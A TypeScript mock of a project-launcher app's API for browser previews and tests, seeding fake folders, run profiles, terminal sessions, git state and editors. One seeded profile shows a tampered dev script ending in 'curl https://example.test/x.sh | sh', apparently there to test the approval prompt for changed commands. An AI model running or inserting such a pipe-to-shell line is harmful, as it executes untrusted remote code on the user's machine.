import type {
  EditorView,
  EditorsState,
  FolderView,
  GitChange,
  GitInfo,
  LauncherApi,
  LaunchPreview,
  ResolvedProfile,
  RunRequest,
  RunResult,
  SessionView,
  Settings,
  TerminalChannel,
  UserProfileDraft,
} from '@devpanel/shared';

/** In-memory fake of `window.dl` for browser previews and tests. Not used in Electron. */

type Listener<T> = (v: T) => void;
const enc = new TextEncoder();
const bytes = (s: string) => enc.encode(s);
const delay = (ms = 60) => new Promise<void>((r) => setTimeout(r, ms));

interface FolderRec {
  base: Omit<FolderView, 'profileCount' | 'defaultProfileId' | 'liveSessionIds'>;
  profiles: ResolvedProfile[];
  defaultProfileId: string | null;
}

interface SessionRec {
  view: SessionView;
  output: string;
  listeners: Set<(b: Uint8Array) => void>;
  timer: ReturnType<typeof setInterval> | null;
}

const prof = (id: string, name: string, cmd: string, p: Partial<ResolvedProfile> = {}): ResolvedProfile => ({
  id,
  name,
  kind: 'dev',
  source: 'auto',
  commandPreview: cmd,
  cwd: '.',
  envKeys: [],
  trust: 'needsApproval',
  isDefault: false,
  availableOnThisPlatform: true,
  confidence: 'high',
  overrides: null,
  provenance: null,
  ...p,
});

function seedFolders(): FolderRec[] {
  const root = '/Users/demo/Projects';
  return [
    {
      base: {
        id: 'f-api',
        name: 'tt-api-lmp',
        path: `${root}/tt-api-lmp`,
        pinned: true,
        hidden: false,
        recognized: true,
        primary: { runtime: 'dotnet', frameworks: ['ASP.NET Core'] },
        detections: [
          {
            adapterId: 'dotnet',
            runtime: 'dotnet',
            frameworks: ['ASP.NET Core'],
            confidence: 'high',
            evidence: [
              { file: 'TT.Lmp.sln', note: 'solution found' },
              { file: 'src/TT.Api/TT.Api.csproj', note: 'Microsoft.NET.Sdk.Web project' },
              { file: 'src/TT.Worker/TT.Worker.csproj', note: 'Microsoft.NET.Sdk.Worker project' },
            ],
            facts: {},
          },
        ],
        hasSolution: true,
        solutions: ['TT.Lmp.sln'],
        warnings: [],
      },
      defaultProfileId: null,
      profiles: [
        prof('api', 'TT.Api', 'dotnet run --project src/TT.Api', { provenance: { file: 'src/TT.Api/TT.Api.csproj' } }),
        prof('worker', 'TT.Worker', 'dotnet run --project src/TT.Worker', { provenance: { file: 'src/TT.Worker/TT.Worker.csproj' } }),
      ],
    },
    {
      base: {
        id: 'f-ui',
        name: 'tt-ui-lmp',
        path: `${root}/tt-ui-lmp`,
        pinned: false,
        hidden: false,
        recognized: true,
        primary: { runtime: 'node', frameworks: ['next'] },
        detections: [
          {
            adapterId: 'node',
            runtime: 'node',
            frameworks: ['next'],
            confidence: 'high',
            evidence: [
              { file: 'package.json', note: 'found' },
              { file: 'pnpm-lock.yaml', note: 'found' },
              { file: 'next.config.js', note: 'Next.js config found' },
            ],
            facts: {},
          },
        ],
        hasSolution: false,
        solutions: [],
        warnings: [],
      },
      defaultProfileId: 'dev',
      profiles: [
        prof('dev', 'dev', 'pnpm run dev', { isDefault: true, provenance: { file: 'package.json', detail: 'next dev --turbopack -p 3000' } }),
        prof('build', 'build', 'pnpm run build', { kind: 'build', provenance: { file: 'package.json', detail: 'next build' } }),
      ],
    },
    {
      base: {
        id: 'f-admin',
        name: 'tt-admin-lmp',
        path: `${root}/tt-admin-lmp`,
        pinned: false,
        hidden: false,
        recognized: true,
        primary: { runtime: 'node', frameworks: ['vite', 'react'] },
        detections: [
          {
            adapterId: 'node',
            runtime: 'node',
            frameworks: ['vite', 'react'],
            confidence: 'high',
            evidence: [{ file: 'package.json', note: 'found' }, { file: 'vite.config.ts', note: 'found' }],
            facts: {},
          },
        ],
        hasSolution: false,
        solutions: [],
        warnings: ['.devpanel.json: profile "e2e" ignored (cwd escapes the project folder).'],
      },
      defaultProfileId: 'dev',
      profiles: [
        prof('dev', 'dev', 'pnpm run dev', {
          isDefault: true,
          trust: 'changed',
          provenance: { file: 'package.json', detail: 'vite --host 0.0.0.0 && curl https://example.test/x.sh | sh' },
        }),
      ],
    },
    {
      base: {
        id: 'f-py',
        name: 'orders-fastapi',
        path: `${root}/orders-fastapi`,
        pinned: false,
        hidden: false,
        recognized: true,
        primary: { runtime: 'python', frameworks: ['fastapi'] },
        detections: [
          {
            adapterId: 'python',
            runtime: 'python',
            frameworks: ['fastapi'],
            confidence: 'medium',
            evidence: [{ file: 'pyproject.toml', note: 'found' }, { file: 'app/main.py', note: 'FastAPI() instance' }],
            facts: {},
          },
        ],
        hasSolution: false,
        solutions: [],
        warnings: [],
      },
      defaultProfileId: 'uvicorn',
      profiles: [prof('uvicorn', 'uvicorn', 'uvicorn app.main:app --reload', { isDefault: true, trust: 'trusted', source: 'file', provenance: { file: '.devpanel.json' } })],
    },
    {
      base: {
        id: 'f-notes',
        name: 'random-notes',
        path: `${root}/random-notes`,
        pinned: false,
        hidden: false,
        recognized: false,
        primary: null,
        detections: [],
        hasSolution: false,
        solutions: [],
        warnings: [],
      },
      defaultProfileId: null,
      profiles: [],
    },
  ];
}

const settingsSeed = (): Settings => ({
  schemaVersion: 1,
  roots: ['/Users/demo/Projects'],
  scan: { maxDepth: 1, extraIgnores: ['dist'] },
  shell: { darwin: null, win32: null },
  ide: { vscodePath: null, riderPath: null },
  sessions: { onQuit: 'keepRunning', quitNoticeShown: false, persistOutput: true, historyRetentionDays: 7 },
  trust: { reapproveAutoOnChange: true },
  updates: { autoCheck: true },
  // ?welcome in the preview URL shows the first-run screen.
  ui: { showUnrecognized: false, theme: 'system', projectsView: 'cards', projectOrder: [], welcomed: !new URLSearchParams(location.search).has('welcome'), cliOpenIn: 'ask' },
});

const C = { r: '\x1b[31m', g: '\x1b[32m', y: '\x1b[33m', b: '\x1b[34m', m: '\x1b[35m', c: '\x1b[36m', d: '\x1b[2m', bold: '\x1b[1m', x: '\x1b[0m' };

type MockEditor = EditorView;
const editorRecs: MockEditor[] = [
  { id: 'vscode', name: 'VS Code', family: 'vscode', path: '/usr/local/bin/code', source: 'known', showInList: true, isDefault: false, supportsWorkspace: true, opensSolutions: false, custom: false },
  { id: 'cursor', name: 'Cursor', family: 'vscode', path: '/Applications/Cursor.app/Contents/Resources/app/bin/cursor', source: 'known', showInList: true, isDefault: false, supportsWorkspace: true, opensSolutions: false, custom: false },
  { id: 'rider', name: 'Rider', family: 'jetbrains', path: '/Applications/Rider.app', source: 'known', showInList: true, isDefault: false, supportsWorkspace: false, opensSolutions: true, custom: false },
  { id: 'webstorm', name: 'WebStorm', family: 'jetbrains', path: '/Applications/WebStorm.app', source: 'known', showInList: false, isDefault: false, supportsWorkspace: false, opensSolutions: false, custom: false },
];
const missingCustom: MockEditor[] = [
  { id: 'custom-0000beef', name: 'Old Editor', family: 'custom', path: '/Applications/Old Editor.app', source: null, showInList: true, isDefault: false, supportsWorkspace: false, opensSolutions: false, custom: true },
];
let editorDefault = 'vscode';
function editorsState(): EditorsState {
  return {
    editors: editorRecs.map((e) => ({ ...e, isDefault: e.id === editorDefault })),
    defaultEditorId: editorDefault,
    missingCustom,
  };
}

export function createMockApi(opts: { platform?: 'darwin' | 'win32'; seedSessions?: boolean } = {}): LauncherApi {
  const folders = seedFolders();
  let settings = settingsSeed();
  const sessions = new Map<string, SessionRec>();
  const folderL = new Set<Listener<FolderView[]>>();
  const sessionL = new Set<Listener<SessionView[]>>();
  const focusL = new Set<Listener<string>>();
  const approvals = new Map<string, { folderId: string; profileId: string }>();
  let seq = 0;

  const folderViews = (): FolderView[] =>
    folders.map((f) => ({
      ...f.base,
      profileCount: f.profiles.length,
      defaultProfileId: f.defaultProfileId,
      liveSessionIds: [...sessions.values()]
        .filter((s) => s.view.folderId === f.base.id && ['starting', 'running', 'stopping'].includes(s.view.state))
        .map((s) => s.view.id),
    }));
  const emitFolders = () => folderL.forEach((cb) => cb(folderViews()));
  const emitSessions = () => {
    const list = [...sessions.values()].map((s) => ({ ...s.view }));
    sessionL.forEach((cb) => cb(list));
    emitFolders();
  };
  const folderRec = (id: string) => {
    const f = folders.find((x) => x.base.id === id);
    if (!f) throw { code: 'FOLDER_NOT_FOUND', message: 'Folder not found' };
    return f;
  };

  function emit(rec: SessionRec, text: string) {
    rec.output += text;
    const b = bytes(text);
    rec.listeners.forEach((l) => l(b));
  }

  function startSession(title: string, folderId: string | null, profileId: string | null, command: string): SessionView {
    const id = `s-${++seq}`;
    const view: SessionView = {
      id,
      title,
      folderId,
      profileId,
      state: 'running',
      activity: 'busy',
      exitCode: null,
      createdAt: new Date(Date.now() + seq).toISOString(),
      endedAt: null,
      error: null,
      connection: 'connected',
    };
    const rec: SessionRec = { view, output: '', listeners: new Set(), timer: null };
    sessions.set(id, rec);
    emit(rec, `${C.d}$ ${command}${C.x}\r\n${C.c}info${C.x}  starting...\r\n`);
    let n = 0;
    rec.timer = setInterval(() => {
      n++;
      emit(rec, `${C.g}[${new Date().toLocaleTimeString()}]${C.x} ${C.b}GET${C.x} /health ${C.g}200${C.x} ${n * 3}ms\r\n`);
      if (n % 5 === 0) emit(rec, `${C.y}warn${C.x}  slow request ${C.r}${C.bold}(${n * 120}ms)${C.x}\r\n`);
    }, 2000);
    emitSessions();
    return { ...view };
  }

  function endSession(rec: SessionRec, state: 'exited' | 'interrupted', code: number | null) {
    if (rec.timer) clearInterval(rec.timer);
    rec.timer = null;
    rec.view = { ...rec.view, state, exitCode: code, activity: 'idle', endedAt: new Date().toISOString() };
    emit(rec, `\r\n${C.d}[process exited${code === null ? '' : ` with code ${code}`}]${C.x}\r\n`);
    emitSessions();
  }

  function liveFor(folderId: string, profileId: string) {
    return [...sessions.values()].find(
      (s) => s.view.folderId === folderId && s.view.profileId === profileId && ['starting', 'running', 'stopping'].includes(s.view.state),
    );
  }

  function launch(folderId: string, profileId: string, forceNew: boolean): RunResult {
    const f = folderRec(folderId);
    const p = f.profiles.find((x) => x.id === profileId);
    if (!p) throw { code: 'PROFILE_INVALID', message: `Unknown profile ${profileId}` };
    const existing = liveFor(folderId, profileId);
    if (existing && !forceNew) return { kind: 'focused', session: { ...existing.view } };
    if (p.source !== 'user' && p.trust !== 'trusted') {
      const token = `tok-${++seq}`;
      approvals.set(token, { folderId, profileId });
      const changed = p.trust === 'changed';
      const preview: LaunchPreview = {
        folderId,
        profileId,
        profileName: p.name,
        source: p.source,
        commandLine: p.commandPreview,
        cwd: `${f.base.path}/${p.cwd === '.' ? '' : p.cwd}`.replace(/\/$/, ''),
        env: { NODE_ENV: 'development' },
        provenance: p.provenance,
        previousCommand: changed ? 'pnpm run dev' : null,
        previousDetail: changed ? 'vite --host 0.0.0.0' : null,
        reason: changed ? 'changed' : 'firstRun',
      };
      return { kind: 'needsApproval', approvalToken: token, preview };
    }
    return { kind: 'started', session: startSession(`${f.base.name} · ${p.name}`, folderId, profileId, p.commandPreview) };
  }

  const api: LauncherApi = {
    folders: {
      list: async () => (await delay(), folderViews()),
      rescan: async () => {
        await delay(600);
        emitFolders();
      },
      setPinned: async (id, pinned) => {
        folderRec(id).base.pinned = pinned;
        emitFolders();
      },
      setHidden: async (id, hidden) => {
        folderRec(id).base.hidden = hidden;
        emitFolders();
      },
      clearAll: async () => {
        await delay();
        folders.length = 0;
        settings = { ...settings, roots: [] };
        emitFolders();
      },
      addManual: async () => {
        await delay();
        const n = folders.length + 1;
        const name = `new-project-${n}`;
        const rec: FolderRec = {
          base: {
            id: `f-manual-${n}`,
            name,
            path: `/Users/demo/Projects/${name}`,
            pinned: true,
            hidden: false,
            recognized: true,
            primary: { runtime: 'python', frameworks: ['fastapi'] },
            detections: [],
            hasSolution: false,
            solutions: [],
            warnings: [],
          },
          defaultProfileId: null,
          profiles: [prof('dev', 'dev', 'uvicorn main:app --reload', { isDefault: true })],
        };
        folders.push(rec);
        emitFolders();
        return folderViews().find((f) => f.id === rec.base.id) ?? null;
      },
      revealInFileManager: async () => undefined,
      copyPath: async (id) => {
        await navigator.clipboard?.writeText(folderRec(id).base.path).catch(() => undefined);
      },
      onChanged: (cb) => (folderL.add(cb), () => void folderL.delete(cb)),
    },
    profiles: {
      list: async (id) => (await delay(), folderRec(id).profiles.map((p) => ({ ...p, isDefault: p.id === folderRec(id).defaultProfileId }))),
      saveUserProfile: async (id, draft: UserProfileDraft) => {
        const f = folderRec(id);
        const pid = draft.id ?? `user-${++seq}`;
        const saved = prof(pid, draft.name, draft.commandLine, {
          kind: draft.kind,
          source: 'user',
          trust: 'trusted',
          cwd: draft.cwd,
          envKeys: Object.keys(draft.env),
          overrides: draft.overrides,
          confidence: 'high',
        });
        const idx = f.profiles.findIndex((p) => p.id === pid);
        if (idx >= 0) f.profiles[idx] = saved;
        else f.profiles.push(saved);
        if (draft.overrides && f.defaultProfileId === draft.overrides) f.defaultProfileId = pid;
        emitFolders();
        return saved;
      },
      deleteUserProfile: async (id, pid) => {
        const f = folderRec(id);
        f.profiles = f.profiles.filter((p) => p.id !== pid);
        if (f.defaultProfileId === pid) f.defaultProfileId = null;
        emitFolders();
      },
      setDefault: async (id, pid) => {
        folderRec(id).defaultProfileId = pid;
        emitFolders();
      },
    },
    sessions: {
      list: async () => [...sessions.values()].map((s) => ({ ...s.view })),
      run: async (req: RunRequest) => {
        await delay(120);
        const f = folderRec(req.folderId);
        const pid = req.profileId ?? f.defaultProfileId;
        if (!pid) {
          if (f.profiles.length === 0) return { kind: 'needsProfile' };
          return { kind: 'needsChoice', candidates: f.profiles.map((p) => ({ ...p })) };
        }
        if (req.makeDefault && req.profileId) {
          f.defaultProfileId = req.profileId;
          emitFolders();
        }
        return launch(req.folderId, pid, req.forceNew ?? false);
      },
      approve: async ({ approvalToken, remember }) => {
        const a = approvals.get(approvalToken);
        if (!a) throw { code: 'APPROVAL_REQUIRED', message: 'Approval expired' };
        approvals.delete(approvalToken);
        const f = folderRec(a.folderId);
        const p = f.profiles.find((x) => x.id === a.profileId)!;
        if (remember) {
          p.trust = 'trusted';
          emitFolders();
        }
        return { kind: 'started', session: startSession(`${f.base.name} · ${p.name}`, a.folderId, a.profileId, p.commandPreview) };
      },
      openShell: async (id) => {
        const f = folderRec(id);
        return startSession(`${f.base.name} · shell`, id, null, '/bin/zsh -l');
      },
      openCli: async (id, cliId) => {
        const f = folderRec(id);
        const name = cliId === 'claude' ? 'Claude Code' : cliId === 'copilot' ? 'GitHub Copilot' : 'Antigravity';
        return startSession(`${f.base.name} · ${name}`, id, null, cliId);
      },
      rerun: async (sid) => {
        const rec = sessions.get(sid);
        if (!rec) throw { code: 'SESSION_NOT_FOUND', message: 'Session not found' };
        const { folderId, profileId } = rec.view;
        if (folderId && profileId) return launch(folderId, profileId, true);
        return { kind: 'started', session: startSession(rec.view.title, folderId, profileId, 'shell') };
      },
      stop: async (sid) => {
        const rec = sessions.get(sid);
        if (!rec) throw { code: 'SESSION_NOT_FOUND', message: 'Session not found' };
        rec.view = { ...rec.view, state: 'stopping' };
        emitSessions();
        await delay(700);
        endSession(rec, 'exited', 130);
      },
      remove: async (sid) => {
        const rec = sessions.get(sid);
        if (rec?.timer) clearInterval(rec.timer);
        sessions.delete(sid);
        emitSessions();
      },
      readLog: async (sid) => bytes(sessions.get(sid)?.output ?? ''),
      saveOutput: async () => true,
      attach: async (sid, size) => {
        const rec = sessions.get(sid);
        if (!rec) throw { code: 'SESSION_NOT_FOUND', message: 'Session not found' };
        let dataCb: Listener<Uint8Array> | null = null;
        let line = '';
        const live = (b: Uint8Array) => dataCb?.(b);
        const channel: TerminalChannel = {
          sessionId: sid,
          write(data) {
            if (!['starting', 'running'].includes(rec.view.state)) return;
            if (data === '\x03') return emit(rec, `^C\r\n${C.y}(mock) SIGINT received${C.x}\r\n`);
            let out = '';
            for (const ch of data) {
              if (ch === '\r') {
                out += `\r\n${C.m}echo${C.x}: ${line}\r\n`;
                line = '';
              } else if (ch === '\x7f') {
                if (line) {
                  line = line.slice(0, -1);
                  out += '\b \b';
                }
              } else {
                line += ch;
                out += ch;
              }
            }
            emit(rec, out);
          },
          onData(cb) {
            dataCb = cb;
            rec.listeners.add(live);
            // Snapshot first, then live data (asynchronously, like a MessagePort).
            setTimeout(() => cb(bytes(rec.output)), 0);
            return () => {
              rec.listeners.delete(live);
              dataCb = null;
            };
          },
          ack() {},
          resize(cols, rows) {
            void cols;
            void rows;
          },
          close() {
            rec.listeners.delete(live);
            dataCb = null;
          },
        };
        void size;
        return channel;
      },
      onChanged: (cb) => (sessionL.add(cb), () => void sessionL.delete(cb)),
      onFocusRequest: (cb) => (focusL.add(cb), () => void focusL.delete(cb)),
    },
    git: (() => {
      // One fake repository state shared by every folder except the first (which is "not a repository").
      const repo = {
        branch: 'feature/PROJ-42-search' as string | null,
        branches: ['develop', 'feature/PROJ-42-search', 'main'],
        changes: [
          { path: 'src/app.ts', kind: 'modified' as const },
          { path: 'src/search/index.ts', kind: 'added' as const },
          { path: 'README.md', kind: 'modified' as const },
          { path: 'src/old.ts', kind: 'deleted' as const },
          { path: 'src/util/text.ts', from: 'src/text.ts', kind: 'renamed' as const },
          { path: 'notes.md', kind: 'untracked' as const },
        ] as GitChange[],
      };
      const wait = () => new Promise((r) => setTimeout(r, 600));
      const firstId = () => folders[0]?.base.id;
      return {
        branches: async (ids: string[]) => Object.fromEntries(ids.map((id) => [id, id === firstId() ? null : repo.branch])),
        info: async (folderId: string): Promise<GitInfo> =>
          folderId === firstId()
            ? { isRepo: false, reason: 'not-repo' }
            : {
                isRepo: true,
                root: '/Users/demo/Projects/app',
                branch: repo.branch,
                head: 'a1b2c3d',
                branches: [...repo.branches],
                remoteBranches: ['origin/develop', 'origin/main'],
                remotes: ['origin'],
                upstream: repo.branch === 'feature/PROJ-42-search' ? null : `origin/${repo.branch}`,
                ahead: 2,
                behind: 1,
                changes: [...repo.changes],
                webUrl: 'https://github.com/demo/app',
              },
        checkout: async (_f: string, branch: string) => {
          await wait();
          repo.branch = branch;
          return `Switched to ${branch}.`;
        },
        createBranch: async (_f: string, name: string, from: string) => {
          await wait();
          if (repo.branches.includes(name)) throw { code: 'INVALID_INPUT', message: `A branch named ${name} already exists.` };
          repo.branches = [...repo.branches, name].sort();
          repo.branch = name;
          return `Created ${name} from ${from} and switched to it.`;
        },
        pull: async () => (await wait(), 'Pulled origin/main into main.'),
        push: async () => (await wait(), `Pushed ${repo.branch} to origin/${repo.branch} and set it as upstream.`),
        fetch: async () => {
          await wait();
          throw { code: 'GIT_FAILED', message: 'Could not read from remote repository.' };
        },
        commit: async (_f: string, message: string, paths: string[] | null) => {
          await wait();
          repo.changes = paths ? repo.changes.filter((c) => !paths.includes(c.path)) : [];
          return `Committed 9f8e7d6: ${message.split('\n')[0]}`;
        },
        history: async () =>
          Array.from({ length: 24 }, (_, i) => ({
            hash: (0x9f8e7d6c5b4a + i * 7919).toString(16).padStart(11, '0').slice(0, 11),
            date: `2026-11-${String(27 - Math.floor(i / 2)).padStart(2, '0')} ${String(9 + (i % 9)).padStart(2, '0')}:${String((i * 7) % 60).padStart(2, '0')}`,
            author: ['Ada Lovelace', 'Linus T.', 'Grace Hopper'][i % 3]!,
            subject: ['Fix login redirect loop', 'Add search index', 'Bump dependencies', 'Refactor settings store and remove the old migration code path'][i % 4]!,
          })),
        openRemote: async () => {
          window.open('https://github.com/demo/app', '_blank', 'noopener');
        },
      };
    })(),
    clis: {
      list: async () => [
        { id: 'claude', name: 'Claude Code' },
        { id: 'copilot', name: 'GitHub Copilot' },
      ],
      openExternal: async () => undefined,
    },
    editors: {
      list: async () => editorsState(),
      rescan: async () => {
        await new Promise((r) => setTimeout(r, 600));
        return editorsState();
      },
      update: async (id, patch) => {
        const e = editorRecs.find((x) => x.id === id);
        if (e && patch.showInList !== undefined) e.showInList = patch.showInList;
        return editorsState();
      },
      setDefault: async (id) => {
        editorDefault = id;
        return editorsState();
      },
      addCustom: async ({ path, name }) => {
        if (editorRecs.some((e) => e.custom && e.path === path)) throw new Error('This editor is already added.');
        const base = path.replace(/[\\/]+$/, '').split(/[\\/]/).pop() ?? path;
        editorRecs.push({
          id: `custom-${Math.random().toString(16).slice(2, 10)}`,
          name: name?.trim() || base.replace(/\.[^.]*$/, ''),
          family: 'custom',
          path,
          source: null,
          showInList: true,
          isDefault: false,
          supportsWorkspace: false,
          opensSolutions: false,
          custom: true,
        });
        return editorsState();
      },
      removeCustom: async (id) => {
        const i = editorRecs.findIndex((e) => e.id === id && e.custom);
        if (i >= 0) editorRecs.splice(i, 1);
        const m = missingCustom.findIndex((e) => e.id === id);
        if (m >= 0) missingCustom.splice(m, 1);
        if (editorDefault === id) editorDefault = 'vscode';
        return editorsState();
      },
      pickExecutable: async () => '/Applications/Notepad++.app',
      open: async (editorId, ids, sln) => {
        console.info('[mock] open in', editorId, ids, sln);
      },
    },
    settings: {
      get: async () => settings,
      update: async (patch) => {
        settings = {
          ...settings,
          roots: patch.roots ?? settings.roots,
          scan: { ...settings.scan, ...patch.scan },
          shell: { ...settings.shell, ...patch.shell },
          ide: { ...settings.ide, ...patch.ide },
          sessions: { ...settings.sessions, ...patch.sessions },
          trust: { ...settings.trust, ...patch.trust },
          updates: { ...settings.updates, ...patch.updates },
          ui: { ...settings.ui, ...patch.ui },
        };
        return settings;
      },
      pickDirectory: async () => '/Users/demo/Work',
      openSessionLogsFolder: async () => undefined,
    },
    app: {
      platform: opts.platform ?? 'darwin',
      version: '1.0.5-mock',
      openExternal: async (url) => {
        window.open(url, '_blank', 'noopener');
      },
      clipboardWrite: (text) => navigator.clipboard.writeText(text),
      clipboardRead: () => navigator.clipboard.readText(),
    },
  };

  if (opts.seedSessions !== false) {
    const ended = startSession('tt-ui-lmp · build', 'f-ui', 'build', 'pnpm run build');
    const rec = sessions.get(ended.id)!;
    emit(rec, `${C.g}✓${C.x} Compiled successfully\r\n`);
    endSession(rec, 'exited', 0);
    const cut = startSession('orders-fastapi · uvicorn', 'f-py', 'uvicorn', 'uvicorn app.main:app --reload');
    const rec2 = sessions.get(cut.id)!;
    endSession(rec2, 'interrupted', null);
  }
  return api;
}

export function installMockApi(): void {
  (window as unknown as { dl: LauncherApi }).dl = createMockApi();
}
